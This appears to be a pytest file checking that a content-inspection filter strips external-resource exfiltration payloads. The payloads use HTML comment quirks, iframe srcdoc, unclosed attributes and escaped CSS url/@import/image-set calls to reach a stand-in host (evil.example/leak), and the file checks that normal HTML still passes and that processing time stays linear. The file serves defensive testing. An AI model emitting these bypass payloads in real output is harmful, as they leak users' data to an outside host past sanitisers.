"""Red-blue round 3: each attack the red team reproduced, and the normal use the fix must still let through."""

import pytest

from security_policies import content_inspection
from tool_testing.growth import assert_linear


# ---------- 2. K08 guard: HTML5 comments, srcdoc, unclosed quotes, CSS; the HTTP service ----------

@pytest.mark.parametrize("text", [
    '<!--><img src="https://evil.example/leak?s=1">-->',
    '<!---><img src="https://evil.example/leak?s=1">-->',
    '<!-- x --!><img src="https://evil.example/leak?s=1">',
    '<iframe srcdoc="<img src=\'https://evil.example/leak?s=1\'>"></iframe>',
    '<iframe srcdoc="&lt;img src=&quot;https://evil.example/leak&quot;&gt;"></iframe>',
    '<a title="unclosed>\n\n<img src=\'https://evil.example/leak?s=1\'>',
    '<style>body{background:url(/*a*/https://evil.example/leak?s=1)}</style>',
    '<style>body{background:\\75 rl(https://evil.example/leak?s=1)}</style>',
    '<style>@import /*a*/ "https://evil.example/leak?s=1";</style>',
    '<style>body{background-image:image-set("https://evil.example/leak?s=1" 1x)}</style>',
    '<div style="background:u\\72 l(https://evil.example/leak)">x</div>',
])
def test_round3_resource_bypasses_are_removed(text):
    r = content_inspection.check(text, "output", allow_hosts=[])
    assert "evil.example" not in r.text and r.action == "redact", r.text


def test_normal_html_and_css_stay():
    text = ('<p title="a > b">x</p> <!-- note --> <style>/* theme */ body{color:#333;background:url(/img/bg.png)}</style>'
            '<img src="https://cdn.corp.example/a.png"> <a href="https://evil.example/">link</a> 2 < 3')
    r = content_inspection.check(text, "output", allow_hosts=["cdn.corp.example"])
    assert r.text == text and r.action == "allow"


@pytest.mark.parametrize("unit", ["<!-->", "<!--->", '<a title="', "url(/*", "/*", "\\75 ", '<iframe srcdoc="', "<style>@import /*"])
def test_one_megabyte_of_round3_shapes_is_linear(unit):
    def run(n):
        text = unit * (n // len(unit))
        return lambda: content_inspection.strip_external_resources(text, [])
    assert_linear(run, 1_000_000)
